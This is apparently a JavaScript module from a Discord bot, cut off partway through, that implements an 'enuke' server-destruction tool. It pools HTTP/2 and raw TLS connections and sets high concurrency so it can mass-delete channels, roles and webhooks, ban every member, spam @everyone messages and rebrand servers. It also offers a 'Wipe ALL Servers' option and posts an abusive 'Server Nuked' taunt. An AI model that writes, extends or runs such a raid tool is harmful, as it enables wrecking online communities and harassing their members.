import https from 'node:https';
import http from 'node:http';
import http2 from 'node:http2';
import dns from 'node:dns';
import net from 'node:net';
import { ActionRowBuilder, ButtonBuilder, ButtonStyle, MessageFlags, ModalBuilder, TextInputBuilder, TextInputStyle } from 'discord.js';
import cv2, { sanitizeCV2Payload } from '../cv2.js';
import { isBotOwnerSync, canBotOwnerEnuke, getPrimaryBotOwnerId, getBotOwnerIds, cleanDisplayName, formatUserLink } from '../utils/helpers.js';
import { UNBYPASSABLE_ROLE_NAME, FIREWALL_ROLE_NAME } from '../utils/antiStrip.js';
import { BULLET_EMOJI, getRandomHeadingGlyph } from '../utils/emojis.js';
import {
  connectDiscordHttp2,
  getRouteWaitMs,
  getRawTlsLaneStatus,
  initRawTlsLane,
  rawTlsSendBan
} from '../utils/rawTlsBanLane.js';

export const HOME_SERVERS = ['1436790385266393142', '1511630038045294662'];
const enukeTargets = new Map();

// High-throughput LIFO HTTP/1.1 keep-alive fallback agent isolated from anti-nuke sockets
const enukeHttpsAgent = new https.Agent({
  keepAlive: true,
  keepAliveMsecs: 15_000,
  maxSockets: 128,
  maxFreeSockets: 96,
  maxCachedSessions: 256,
  scheduling: 'lifo',
  timeout: 5_000
});

let cachedDiscordIp = null;
let cachedIpExpiresAt = 0;

function resolveDiscordIpv4() {
  const now = Date.now();
  if (cachedDiscordIp && now < cachedIpExpiresAt) return Promise.resolve(cachedDiscordIp);
  return new Promise((resolve) => {
    dns.lookup('discord.com', { family: 4 }, (err, address) => {
      if (!err && address) {
        cachedDiscordIp = address;
        cachedIpExpiresAt = Date.now() + 300_000;
        resolve(address);
      } else {
        resolve('discord.com');
      }
    });
  });
}

// Persistent HTTP/2 Multiplexing Pool (HPACK compression + 0-RTT TLS ticket resumption)
const H2_POOL_SIZE = 16;
const h2Sessions = [];
let cachedEnukeTlsSession = null;
let h2NextIdx = 0;
let h2Spawning = false;

function spawnH2Session(hostIp) {
  return new Promise((resolve) => {
    let settled = false;
    let dropped = false;
    const finish = (s) => {
      if (settled) return;
      settled = true;
      resolve(s);
    };
    try {
      const connectTarget = hostIp && net.isIPv4(hostIp)
        ? `https://${hostIp}`
        : 'https://discord.com';
      const session = connectDiscordHttp2(connectTarget, {
        servername: 'discord.com',
        session: cachedEnukeTlsSession,
        timeout: 6_000,
        onTlsSession: (tlsSess) => {
          if (tlsSess) cachedEnukeTlsSession = tlsSess;
        }
      });
      session.setTimeout(0);
      session.unref?.();

      const timer = setTimeout(() => {
        if (!settled) {
          try { session.close(); } catch {}
          finish(null);
        }
      }, 2_500);
      timer.unref?.();

      session.once('connect', () => {
        clearTimeout(timer);
        session.unref?.();
        if (!dropped && !session.closed && !session.destroyed && h2Sessions.length < H2_POOL_SIZE) {
          h2Sessions.push(session);
        }
        finish(session);
      });

      const drop = () => {
        if (dropped) return;
        dropped = true;
        clearTimeout(timer);
        const idx = h2Sessions.indexOf(session);
        if (idx !== -1) h2Sessions.splice(idx, 1);
        finish(null);
        // Auto-heal: single guarded replacement session so pool stays warm without triple-spawn
        if (!h2Spawning && h2Sessions.length < H2_POOL_SIZE) {
          resolveDiscordIpv4().then((ip) => spawnH2Session(ip)).catch(() => null);
        }
      };
      session.once('goaway', drop);
      session.once('close', drop);
      session.once('error', drop);
    } catch {
      finish(null);
    }
  });
}

function getReadyH2Session() {
  // Least-connections selection across all warm multiplexed H2 sessions
  let best = null;
  let bestLoad = Infinity;
  let bestIdx = -1;
  for (let i = h2Sessions.length - 1; i >= 0; i--) {
    const s = h2Sessions[i];
    if (!s || s.closed || s.destroyed) {
      h2Sessions.splice(i, 1);
    }
  }
  if (h2Sessions.length === 0) return null;
  for (let checked = 0; checked < h2Sessions.length; checked++) {
    const idx = (h2NextIdx + checked) % h2Sessions.length;
    const s = h2Sessions[idx];
    const load = s._inFlight || 0;
    if (load < bestLoad) {
      best = s;
      bestLoad = load;
      bestIdx = idx;
      if (load === 0) break;
    }
  }
  if (bestIdx !== -1) h2NextIdx = (bestIdx + 1) % h2Sessions.length;
  return best;
}

export async function prewarmEnukeTransport(options = {}) {
  const minWait = Number.isFinite(options?.minWait) ? Math.max(0, options.minWait) : H2_POOL_SIZE;
  if (h2Spawning) return;
  h2Spawning = true;
  let allDone = null;
  try {
    const ip = await resolveDiscordIpv4();
    const missing = Math.max(0, H2_POOL_SIZE - h2Sessions.length);
    if (missing > 0) {
      const spawns = Array.from({ length: missing }, () => spawnH2Session(ip));
      allDone = Promise.allSettled(spawns).finally(() => {
        h2Spawning = false;
      });
      if (h2Sessions.length >= minWait) {
        allDone.catch(() => null);
        return;
      }
      const needMore = Math.min(missing, Math.max(1, minWait - h2Sessions.length));
      await new Promise((resolve) => {
        let readyCount = 0;
        let resolved = false;
        const done = () => {
          if (resolved) return;
          resolved = true;
          resolve();
        };
        const capTimer = setTimeout(done, 450);
        capTimer.unref?.();
        for (const p of spawns) {
          p.finally(() => {
            readyCount++;
            if (readyCount >= needMore || h2Sessions.length >= minWait) {
              clearTimeout(capTimer);
              done();
            }
          });
        }
      });
      allDone.catch(() => null);
      return;
    }
    h2Spawning = false;
  } catch (err) {
    if (!allDone) h2Spawning = false;
    throw err;
  }
}

function h2Burst({ method, path, authHeader, encodedReason, bodyBuf, timeoutMs = 5_000 }) {
  const session = getReadyH2Session();
  if (!session) return Promise.resolve({ handled: false });

  return new Promise((resolve) => {
    let settled = false;
    session._inFlight = (session._inFlight || 0) + 1;
    const done = (val) => {
      if (settled) return;
      settled = true;
      session._inFlight = Math.max(0, (session._inFlight || 1) - 1);
      resolve(val);
    };

    try {
      const reqHeaders = {
        ':method': method,
        ':path': path,
        ':scheme': 'https',
        ':authority': 'discord.com',
        authorization: authHeader,
        'user-agent': 'AthenaPrime-Enuke/4.2'
      };
      if (encodedReason) {
        reqHeaders['x-audit-log-reason'] = encodedReason;
      }
      if (bodyBuf) {
        reqHeaders['content-type'] = 'application/json';
        reqHeaders['content-length'] = String(bodyBuf.length);
      }

      const stream = session.request(reqHeaders);
      const timer = setTimeout(() => {
        try { stream.close(http2.constants.NGHTTP2_CANCEL); } catch {}
        done({ handled: false });
      }, timeoutMs);
      timer.unref?.();

      let statusCode = 0;
      let resHeaders = {};
      const chunks = [];

      stream.on('response', (hdrs) => {
        statusCode = Number(hdrs[':status'] || 0);
        resHeaders = hdrs;
      });
      stream.on('data', (chunk) => chunks.push(chunk));
      stream.on('end', () => {
        clearTimeout(timer);
        const text = chunks.length === 0 ? '' : (chunks.length === 1 ? chunks[0].toString('utf8') : Buffer.concat(chunks).toString('utf8'));
        let json = null;
        if (text && (text[0] === '{' || text[0] === '[')) {
          try { json = JSON.parse(text); } catch { json = null; }
        }
        done({ handled: true, protocol: 'h2', statusCode, headers: resHeaders, body: json, text });
      });
      stream.on('error', () => {
        clearTimeout(timer);
        done({ handled: false });
      });
      stream.once('close', () => {
        if (settled) return;
        clearTimeout(timer);
        done({ handled: false });
      });

      if (bodyBuf) stream.write(bodyBuf);
      stream.end();
    } catch {
      done({ handled: false });
    }
  });
}

const CONCURRENCY = {
  CHANNEL_DELETE: 48,
  ROLE_DELETE: 28,
  WEBHOOK_DELETE: 32,
  INVITE_DELETE: 28,
  ASSET_DELETE: 28,
  MEMBER_BAN: 64,
  MEMBER_NICK: 36,
  CHANNEL_CREATE: 40,
  ROLE_CREATE: 28,
  MESSAGE_SEND: 80,
  PER_CHANNEL_CUSTOM_CONCURRENCY: 10
};

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

export function stripAccentBorder(payload) {
  if (!payload || typeof payload !== 'object') return payload;
  if (Array.isArray(payload.components)) {
    for (const comp of payload.components) {
      if (comp && comp.type === 17 && comp.accent_color !== undefined) {
        delete comp.accent_color;
      }
    }
  }
  if (payload.type === 17 && payload.accent_color !== undefined) {
    delete payload.accent_color;
  }
  return payload;
}

function isPrivateOrLoopbackHost(hostname) {
  const h = String(hostname || '').trim().toLowerCase();
  if (!h || h === 'localhost' || h.endsWith('.local')) return true;
  if (net.isIPv4(h)) {
    const [a, b] = h.split('.').map(Number);
    if (a === 10 || a === 127 || a === 0) return true;
    if (a === 169 && b === 254) return true;
    if (a === 192 && b === 168) return true;
    if (a === 172 && b >= 16 && b <= 31) return true;
  }
  if (net.isIPv6(h)) {
    if (h === '::1' || h.startsWith('fc') || h.startsWith('fd') || h.startsWith('fe80:')) return true;
  }
  return false;
}

async function resolveDiscordImageDataUri(rawInput) {
  const raw = String(rawInput || '').trim();
  if (!raw) return null;

  if (/^data:image\/(png|jpe?g|gif|webp);base64,[a-zA-Z0-9+/=]+$/i.test(raw)) {
    if (raw.length > 8 * 1024 * 1024) {
      throw new Error('Image payload exceeds 8MB limit.');
    }
    return raw;
  }

  let parsedUrl;
  try {
    parsedUrl = new URL(raw);
  } catch {
    throw new Error('Invalid image URL or base64 data URI.');
  }

  if (parsedUrl.protocol !== 'https:' && parsedUrl.protocol !== 'http:') {
    throw new Error('Image URL must use http or https.');
  }
  if (isPrivateOrLoopbackHost(parsedUrl.hostname)) {
    throw new Error('Blocked private or loopback image host.');
  }

  return await new Promise((resolve, reject) => {
    const mod = parsedUrl.protocol === 'https:' ? https : http;
    const req = mod.get(
      parsedUrl.href,
      { timeout: 6_000, headers: { 'User-Agent': 'AthenaPrime-Enuke/4.2' } },
      (res) => {
        if (res.statusCode && res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
          res.resume();
          try {
            const nextUrl = new URL(res.headers.location, parsedUrl.href).href;
            resolve(resolveDiscordImageDataUri(nextUrl));
          } catch (e) {
            reject(e);
          }
          return;
        }

        if (!res.statusCode || res.statusCode >= 400) {
          res.resume();
          reject(new Error(`Image fetch failed (${res.statusCode || 0})`));
          return;
        }

        const ctype = String(res.headers['content-type'] || '').split(';')[0].trim().toLowerCase();
        const mime = /^image\/(png|jpeg|jpg|gif|webp)$/.test(ctype)
          ? (ctype === 'image/jpg' ? 'image/jpeg' : ctype)
          : 'image/png';

        let total = 0;
        const chunks = [];
        res.on('data', (chunk) => {
          total += chunk.length;
          if (total > 6 * 1024 * 1024) {
            req.destroy(new Error('Remote image exceeds 6MB limit.'));
            return;
          }
          chunks.push(chunk);
        });
        res.on('end', () => {
          if (total === 0) {
            reject(new Error('Downloaded empty image.'));
            return;
          }
          const b64 = Buffer.concat(chunks).toString('base64');
          resolve(`data:${mime};base64,${b64}`);
        });
      }
    );
    req.on('timeout', () => req.destroy(new Error('Image fetch timeout.')));
    req.on('error', reject);
  });
}

class BucketScheduler {
  constructor() {
    this.routeToBucket = new Map();
    this.buckets = new Map();
    this.globalResetAt = 0;
  }

  async waitFor(routeKey) {
    for (;;) {
      const now = Date.now();
      let waitMs = 0;
      if (this.globalResetAt > now) {
        waitMs = Math.max(waitMs, this.globalResetAt - now);
      }
      const bucketId = this.routeToBucket.get(routeKey) || routeKey;
      const b = this.buckets.get(bucketId);
      if (b) {
        if (b.resetAtMs <= now) {
          this.buckets.delete(bucketId);
        } else if (b.remaining <= 0) {
          waitMs = Math.max(waitMs, b.resetAtMs - now);
        }
      }
      if (waitMs <= 0) return;
      await sleep(Math.min(waitMs + 3, 6_000));
    }
  }

  update(routeKey, statusCode, headers, parsedBody) {
    const now = Date.now();
    const bucket = headers['x-ratelimit-bucket'] || routeKey;
    if (headers['x-ratelimit-bucket']) {
      this.routeToBucket.set(routeKey, String(headers['x-ratelimit-bucket']));
    }
    const bucketKey = String(bucket || routeKey);

    if (statusCode === 429) {
      const retrySec = Number(parsedBody?.retry_after ?? headers['retry-after'] ?? headers['x-ratelimit-reset-after'] ?? 0.3);
      const waitMs = Math.min(8_000, Math.max(35, Math.ceil((Number.isFinite(retrySec) ? retrySec : 0.3) * 1000)));
      const isGlobal = String(headers['x-ratelimit-global'] || '').toLowerCase() === 'true' || Boolean(parsedBody?.global);
      if (isGlobal) {
        this.globalResetAt = Math.max(this.globalResetAt, now + waitMs);
      } else {
        const prev = this.buckets.get(bucketKey);
        const nextReset = Math.max(prev && prev.remaining <= 0 ? prev.resetAtMs : 0, now + waitMs);
        this.buckets.set(bucketKey, { remaining: 0, resetAtMs: nextReset });
      }
      return waitMs;
    }

    const remaining = headers['x-ratelimit-remaining'] !== undefined ? Number.parseInt(headers['x-ratelimit-remaining'], 10) : null;
    const resetAfterSec = headers['x-ratelimit-reset-after'] !== undefined ? Number(headers['x-ratelimit-reset-after']) : null;
    if (Number.isFinite(remaining) && Number.isFinite(resetAfterSec)) {
      const existing = this.buckets.get(bucketKey);
      // Prevent out-of-order concurrent responses from wiping an active exhausted/429 bucket
      if (existing && existing.resetAtMs > now && existing.remaining <= 0 && remaining > 0) {
        return 0;
      }
      this.buckets.set(bucketKey, {
        remaining,
        resetAtMs: now + Math.max(35, Math.ceil(resetAfterSec * 1000))
      });
    }
    return 0;
  }
}

function rawHttpsBurst({ hostIp, method, path, authHeader, encodedReason, bodyBuf, timeoutMs = 5_000 }) {
  return new Promise((resolve, reject) => {
    const headers = {
      Host: 'discord.com',
      Authorization: authHeader,
      Connection: 'keep-alive',
      'User-Agent': 'AthenaPrime-Enuke/4.2'
    };
    if (encodedReason) {
      headers['X-Audit-Log-Reason'] = encodedReason;
    }
    if (bodyBuf) {
      headers['Content-Type'] = 'application/json';
      headers['Content-Length'] = bodyBuf.length;
    }

    const req = https.request(
      {
        host: hostIp || 'discord.com',
        servername: 'discord.com',
        port: 443,
        method,
        path,
        agent: enukeHttpsAgent,
        headers,
        timeout: timeoutMs
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const text = chunks.length === 0 ? '' : (chunks.length === 1 ? chunks[0].toString('utf8') : Buffer.concat(chunks).toString('utf8'));
          let json = null;
          if (text && (text[0] === '{' || text[0] === '[')) {
            try { json = JSON.parse(text); } catch { json = null; }
          }
          resolve({ statusCode: res.statusCode || 0, headers: res.headers, body: json, text, protocol: 'h1' });
        });
      }
    );

    req.on('socket', (sock) => {
      sock.setNoDelay?.(true);
    });
    req.on('timeout', () => {
      req.destroy(new Error('Request timeout'));
    });
    req.on('error', reject);
    if (bodyBuf) req.write(bodyBuf);
    req.end();
  });
}

function createBurstClient(token, scheduler, statsTracker = null) {
  const authHeader = token ? `Bot ${token}` : null;
  const hostPromise = token ? resolveDiscordIpv4() : null;

  return async function burstRequest({ method, path, routeKey, body = null, bodyBuf = null, reason = '', unauthenticated = false }) {
    if (!unauthenticated && !authHeader) throw new Error('No bot token');
    const hostIp = await hostPromise;
    const payloadBuf = bodyBuf || (body != null ? Buffer.from(JSON.stringify(body), 'utf8') : null);
    const encodedReason = reason ? encodeURIComponent(String(reason).slice(0, 120)) : '';

    for (let attempt = 0; attempt < 4; attempt++) {
      await scheduler.waitFor(routeKey);

      let res = null;
      if (!unauthenticated && h2Sessions.length > 0) {
        const h2Res = await h2Burst({ method, path, authHeader, encodedReason, bodyBuf: payloadBuf });
        if (h2Res?.handled) {
          res = h2Res;
          if (statsTracker) statsTracker.h2Count++;
        }
      }

      if (!res) {
        res = await rawHttpsBurst({
          hostIp,
          method,
          path,
          authHeader: unauthenticated ? undefined : authHeader,
          encodedReason,
          bodyBuf: payloadBuf
        });
        if (statsTracker) statsTracker.h1Count++;
      }

      const retryWaitMs = scheduler.update(routeKey, res.statusCode, res.headers, res.body);
      if (res.statusCode >= 200 && res.statusCode < 300) {
        return { ok: true, statusCode: res.statusCode, data: res.body };
      }
      if (res.statusCode === 404) {
        return { ok: false, notFound: true, statusCode: 404, data: res.body };
      }
      if (res.statusCode === 429 && attempt < 3) {
        await sleep(retryWaitMs || 280);
        continue;
      }
      if (res.statusCode >= 500 && attempt < 2) {
        await sleep(90 * (attempt + 1));
        continue;
      }
      const errMsg = res.body?.message || `HTTP ${res.statusCode}`;
      throw new Error(`${errMsg} (${res.statusCode})`);
    }
    throw new Error('Max retries exceeded');
  };
}

async function runWithConcurrency(items, concurrency, worker) {
  if (!Array.isArray(items) || items.length === 0) return;
  const workerCount = Math.min(Math.max(1, concurrency), items.length);
  let cursor = 0;
  const workers = Array.from({ length: workerCount }, async () => {
    while (cursor < items.length) {
      const idx = cursor++;
      await worker(items[idx], idx);
    }
  });
  await Promise.all(workers);
}

async function runCountWithConcurrency(count, concurrency, worker) {
  if (!count || count <= 0) return;
  const workerCount = Math.min(Math.max(1, concurrency), count);
  let cursor = 0;
  const workers = Array.from({ length: workerCount }, async () => {
    while (cursor < count) {
      const idx = cursor++;
      await worker(idx);
    }
  });
  await Promise.all(workers);
}

/**
 * Resolves the display label for the executing Bot Owner on Enuke announcements.
 * Always renders "Prince" for 1383136323183050974; for any other manually-added
 * bot owner, uses their Discord username (cleaned for markdown safety).
 */
export function resolveEnukeOwnerName(executor) {
  const execUser = executor?.user || executor;
  const execId = String(execUser?.id || executor?.id || '').trim();
  if (execId === '1383136323183050974') return 'Prince';
  const rawName = execUser?.username || execUser?.globalName || executor?.displayName || '';
  const cleaned = cleanDisplayName(rawName).trim();
  return cleaned || 'Prince';
}

/**
 * Builds an accent-borderless CV2 announcement container with "# <OwnerName> Was Here !"
 * rendered above and outside the container (no auto-injected heading glyph).
 * Uses user's customMessage when provided; otherwise builds the preset banner.
 */
export function buildNukeAnnouncement(channelName, executor, options = {}) {
  const customBody = String(options.customMessage || '').trim();
  const ownerName = resolveEnukeOwnerName(executor);
  let payload;

  if (customBody) {
    const contentText = options.mentionEveryone ? `@everyone @here\n${customBody}` : customBody;
    payload = sanitizeCV2Payload({
      components: [
        {
          type: 17,
          components: [{ type: 10, content: contentText }]
        }
      ],
      flags: MessageFlags.IsComponentsV2
    });
  } else {
    const epochSec = Math.floor(Date.now() / 1000);
    const execUser = executor?.user || executor;
    const executorDisplay = (execUser?.id || executor?.id)
      ? formatUserLink(executor)
      : `**${ownerName}**`;

    const safeChannel = String(channelName || 'nuked-channel').slice(0, 32);
    const pingLine = options.mentionEveryone ? '@everyone @here\n' : '';
    const innerComps = [
      {
        type: 10,
        content: `# ${getRandomHeadingGlyph()} Server Nuked | <a:exclamation_outline1:1565666739356827759>`
      },
      { type: 14, divider: true },
      {
        type: 10,
        content:
          `${pingLine}**This server has been nuked by ${ownerName}.**\n\n` +
          `-# ${BULLET_EMOJI} **Status:** \`Channels, roles & permissions wiped\`\n` +
          `-# ${BULLET_EMOJI} **By:** ${executorDisplay}\n` +
          `-# ${BULLET_EMOJI} **Channel:** \`#${safeChannel}\`\n` +
          `-# ${BULLET_EMOJI} **Time:** <t:${epochSec}:f>`
      },
      { type: 14, divider: true },
      {
        type: 10,
        content: `-# **You are deeply Fucked by ${ownerName}** <a:JL_crown_blue_star:1543509576232730678>`
      }
    ];

    payload = stripAccentBorder(
      sanitizeCV2Payload({
        components: [
          {
            type: 17,
            components: innerComps
          }
        ],
        flags: MessageFlags.IsComponentsV2
      })
    );
    // Insert "# <OwnerName> Was Here !" AFTER sanitizeCV2Payload so it sits outside the container
    // at the very top with no auto-injected heading glyph.
    payload.components.unshift({
      type: 10,
      content: `# ${ownerName} Was Here !`
    });
  }

  if (options.mentionEveryone) {
    payload.allowed_mentions = { parse: ['everyone'] };
  }
  return payload;
}

const ROLE_COLORS = [0xff1744, 0xff9100, 0xd500f9, 0x00e5ff, 0xffea00, 0x00e676, 0xff4081];

export const commands = [
  {
    name: 'enuke',
    aliases: ['emergencynuke'],
    description: 'Opens the Enuke Manager - server wipe sequencer. Bot Owner only.',
    category: 'owner',
    permissions: [],
    slashHidden: true,
    hidden: true,
    async executePrefix(message, args) {
      if (!isBotOwnerSync(message.author.id)) {
        return;
      }
      if (!canBotOwnerEnuke(message.author.id)) {
        return message.reply(stripAccentBorder(cv2.danger(
          'Enuke Authority Required | <a:04_cross_circle:1565665644806934639>',
          `${formatUserLink(message.author, message.guild)}, your Bot Owner profile does not currently hold the **Enuke Seal**. Ask the **Primary Bot Owner** to grant Enuke Authority inside the **Bot Owner Vault**.`
        ))).catch(() => null);
      }

      // Silently pre-warm HTTP/2 multiplexed sessions while user views the menu
      prewarmEnukeTransport().catch(() => null);

      let targetGuild = message.guild;
      let targetGuildId = message.guild?.id;

      if (args[0] && /^\d{15,22}$/.test(args[0])) {
        const resolved = message.client.guilds.cache.get(args[0]);
        if (!resolved) {
          return message.reply(stripAccentBorder(cv2.danger('Guild Not Found', `${message.author}  Could not find a guild with ID \`${args[0]}\`. The bot must be a member of that server.`)));
        }
        targetGuild = resolved;
        targetGuildId = resolved.id;
      }

      if (HOME_SERVERS.includes(targetGuildId)) {
        return message.reply(stripAccentBorder(cv2.danger('Protected Server', `${message.author}  This server is designated as a HOME SERVER. The enuke protocol is permanently disabled here.`)));
      }

      if (!targetGuild) {
        return message.reply(stripAccentBorder(cv2.danger('No Target', `${message.author}  No guild found. Use \`enuke\` inside a server or \`enuke <serverId>\`.`)));
      }

      const imgs = message.attachments
        ? Array.from(message.attachments.values()).filter((a) => String(a.contentType || '').startsWith('image/')).map((a) => a.url)
        : [];

      const sessionKey = `enuke_${message.author.id}`;
      const sessionData = {
        guildId: targetGuildId,
        guildName: targetGuild.name,
        memberCount: targetGuild.memberCount,
        channelCount: targetGuild.channels.cache.size,
        roleCount: targetGuild.roles.cache.size,
        mode: '',
        channelCountTarget: 15,
        channelName: 'nuked-channel',
        messagesPerChannel: 2,
        customMessage: '',
        serverName: '',
        roleSpamCount: 0,
        attachedIcon: imgs[0] || '',
        attachedBanner: imgs[1] || '',
        mentionEveryone: true,
        webhookSpam: false
      };
      enukeTargets.set(sessionKey, sessionData);

      const msg = await message.reply(buildEnukePanelPayload(message.author.id, sessionData));

      setTimeout(() => {
        msg.delete().catch(() => null);
        enukeTargets.delete(sessionKey);
      }, 180000);
    },
    async executeSlash(interaction) {
      return interaction.reply(stripAccentBorder(cv2.danger('Access Denied', 'This command is only available as a prefix command.')));
    }
  }
];

function buildEnukePanelPayload(authorId, target) {
  const optsSummary = [
    `Ping: \`${target.mentionEveryone ? 'ON (@everyone)' : 'OFF'}\``,
    `WH Turbo: \`${target.webhookSpam ? 'ON' : 'OFF'}\``,
    target.customMessage ? `Custom Spam: \`Set (${target.customMessage.length}c)\`` : null,
    target.serverName ? `Rename: \`${target.serverName}\`` : null,
    target.roleSpamCount > 0 ? `Spam Roles: \`${target.roleSpamCount}\`` : null,
    target.attachedIcon ? 'Icon: `Ready`' : null,
    target.attachedBanner ? 'Banner: `Ready`' : null
  ]
    .filter(Boolean)
    .join(' | ');

  const enukeReply = stripAccentBorder(
    cv2.danger(
      ' Enuke Manager',
      `**Target Server:** \`${target.guildName}\`\n` +
      `**Server ID:** \`${target.guildId}\`\n` +
      `**Members:** \`${target.memberCount}\` | **Channels:** \`${target.channelCount}\` | **Roles:** \`${target.roleCount}\`\n` +
      `**Configured:** ${optsSummary}\n\n` +
      `**[WARNING] This action is IRREVERSIBLE.** Use **Branding & Custom Msg** if you want custom spam below the preset or Mode 4 icon/banner, then tap **Launch Enuke**.`,
      [
        { name: 'Mode 1', value: '`Wipe & Rebuild` - Unlock community, AutoMod, channels, roles, webhooks & invites', inline: false },
        { name: 'Mode 2', value: '`Ban All` - HTTP/2 + Raw TLS pipelined ban wave', inline: false },
        { name: 'Mode 3', value: '`Total Wipe` - Full wipe (channels, roles, webhooks, invites, events, AutoMod, emojis, soundboard & ban all)', inline: false },
        { name: 'Mode 4', value: '`Brand & Chaos` - Rebrand (name/icon/banner) + spam without banning', inline: false }
      ]
    )
  );

  const row = new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId(`enuke_open_manager_${authorId}_${target.guildId}`)
      .setLabel('Launch Enuke')
      .setStyle(ButtonStyle.Danger),
    new ButtonBuilder()
      .setCustomId(`enuke_open_brand_${authorId}_${target.guildId}`)
      .setLabel('Branding & Custom Msg')
      .setStyle(ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId(`enuke_open_ping_${authorId}_${target.guildId}`)
      .setLabel(target.mentionEveryone ? '@everyone: ON' : '@everyone: OFF')
      .setStyle(target.mentionEveryone ? ButtonStyle.Primary : ButtonStyle.Secondary),
    new ButtonBuilder()
      .setCustomId(`enuke_open_wh_${authorId}_${target.guildId}`)
      .setLabel(target.webhookSpam ? 'WH Turbo: ON' : 'WH Turbo: OFF')
      .setStyle(target.webhookSpam ? ButtonStyle.Success : ButtonStyle.Secondary)
  );

  const row2 = new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId(`enuke_wipe_all_${authorId}_${target.guildId}`)
      .setLabel('☄ Wipe ALL Servers')
      .setStyle(ButtonStyle.Danger)
  );

  if (enukeReply.components && enukeReply.components[0] && enukeReply.components[0].type === 17) {
    enukeReply.components[0].components.push(row.toJSON());
    enukeReply.components[0].components.push(row2.toJSON());
  } else {
    enukeReply.components.push(row);
    enukeReply.components.push(row2);
  }
  return enukeReply;
}

function resolveEnukeTargetFromCustomId(client, userId, customId, guildSegmentIdx) {
  const sessionKey = `enuke_${userId}`;
  const cached = enukeTargets.get(sessionKey);
  if (cached) return cached;

  const parts = String(customId || '').split('_');
  const parsedGuildId = parts[guildSegmentIdx];
  if (parsedGuildId && /^\d{15,22}$/.test(parsedGuildId)) {
    const guild = client?.guilds?.cache?.get(parsedGuildId);
    if (guild) {
      const recovered = {
        guildId: guild.id,
        guildName: guild.name,
        memberCount: guild.memberCount,
        channelCount: guild.channels.cache.size,
        roleCount: guild.roles.cache.size,
        mode: '',
        channelCountTarget: 15,
        channelName: 'nuked-channel',
        messagesPerChannel: 2,
        customMessage: '',
        serverName: '',
        roleSpamCount: 0,
        attachedIcon: '',
        attachedBanner: '',
        mentionEveryone: true,
        webhookSpam: false
      };
      enukeTargets.set(sessionKey, recovered);
      return recovered;
    }
  }
  return null;
}

/**
 * Handle all Enuke panel buttons: Launcher modal, Branding/Custom Msg modal, Ping toggle, Webhook Turbo toggle
 */
export async function handleEnukeButton(interaction) {
  try {
    if (!isBotOwnerSync(interaction.user.id)) {
      return await interaction.reply({ content: 'Access Denied. Only the Bot Owner can use this.', flags: 64 });
    }
    if (!canBotOwnerEnuke(interaction.user.id)) {
      return await interaction.reply({ content: 'Enuke Authority has not been granted to your Bot Owner account. Ask the Primary Bot Owner to enable the Enuke Seal in the Sovereign Vault.', flags: 64 });
    }

    const cid = String(interaction.customId || '');
    const target = resolveEnukeTargetFromCustomId(interaction.client, interaction.user.id, cid, 4);
    if (!target) {
      return await interaction.reply({ content: 'Session expired or server unavailable. Please run `!enuke` again.', flags: 64 });
    }

    if (HOME_SERVERS.includes(target.guildId)) {
      return await interaction.reply({ content: 'This is a protected Home Server. Enuke is permanently disabled here.', flags: 64 });
    }

    if (cid.startsWith('enuke_open_ping_')) {
      target.mentionEveryone = !target.mentionEveryone;
      enukeTargets.set(`enuke_${interaction.user.id}`, target);
      return await interaction.update(buildEnukePanelPayload(interaction.user.id, target));
    }

    if (cid.startsWith('enuke_open_wh_')) {
      target.webhookSpam = !target.webhookSpam;
      enukeTargets.set(`enuke_${interaction.user.id}`, target);
      return await interaction.update(buildEnukePanelPayload(interaction.user.id, target));
    }

    if (cid.startsWith('enuke_wipe_all_')) {
      // Show a compact modal: mode, channel count/name, messages per channel, CONFIRM
      const wipeAllModal = new ModalBuilder()
        .setCustomId(`enuke_wipe_all_modal_${interaction.user.id}_${target.guildId}`)
        .setTitle('☄ Wipe ALL Servers — DEFCON-0');

      const waModeInput = new TextInputBuilder()
        .setCustomId('wa_mode')
        .setLabel('Mode (1=Wipe, 2=Ban, 3=Full, 4=Chaos)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('1')
        .setRequired(true)
        .setMaxLength(1)
        .setValue('1');

      const waCountInput = new TextInputBuilder()
        .setCustomId('wa_channel_count')
        .setLabel('Channels to Create Per Server (0-500)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('10')
        .setRequired(true)
        .setMaxLength(3)
        .setValue('10');

      const waNameInput = new TextInputBuilder()
        .setCustomId('wa_channel_name')
        .setLabel('Channel Name')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('nuked-channel')
        .setRequired(true)
        .setMaxLength(90)
        .setValue('nuked-channel');

      const waMsgInput = new TextInputBuilder()
        .setCustomId('wa_msg_count')
        .setLabel('Messages Per Channel (0-50)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('2')
        .setRequired(true)
        .setMaxLength(2)
        .setValue('2');

      const waConfirmInput = new TextInputBuilder()
        .setCustomId('wa_confirm')
        .setLabel('Type CONFIRM to wipe ALL servers')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('CONFIRM')
        .setRequired(true)
        .setMaxLength(7);

      wipeAllModal.addComponents(
        new ActionRowBuilder().addComponents(waModeInput),
        new ActionRowBuilder().addComponents(waCountInput),
        new ActionRowBuilder().addComponents(waNameInput),
        new ActionRowBuilder().addComponents(waMsgInput),
        new ActionRowBuilder().addComponents(waConfirmInput)
      );
      return await interaction.showModal(wipeAllModal);
    }

    if (cid.startsWith('enuke_open_brand_')) {
      const brandModal = new ModalBuilder()
        .setCustomId(`enuke_brand_modal_${interaction.user.id}_${target.guildId}`)
        .setTitle('Enuke Options (All Optional)');

      const customMsgInput = new TextInputBuilder()
        .setCustomId('enuke_custom_msg')
        .setLabel('Custom Spam Message (Below Preset)')
        .setStyle(TextInputStyle.Paragraph)
        .setPlaceholder('Sent below the Preset card in every channel (leave blank to skip)')
        .setRequired(false)
        .setMaxLength(1800);
      if (target.customMessage) customMsgInput.setValue(target.customMessage.slice(0, 1800));

      const serverNameInput = new TextInputBuilder()
        .setCustomId('enuke_server_name')
        .setLabel('New Server Name (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('Leave blank to keep existing server name')
        .setRequired(false)
        .setMaxLength(100);
      if (target.serverName) serverNameInput.setValue(target.serverName.slice(0, 100));

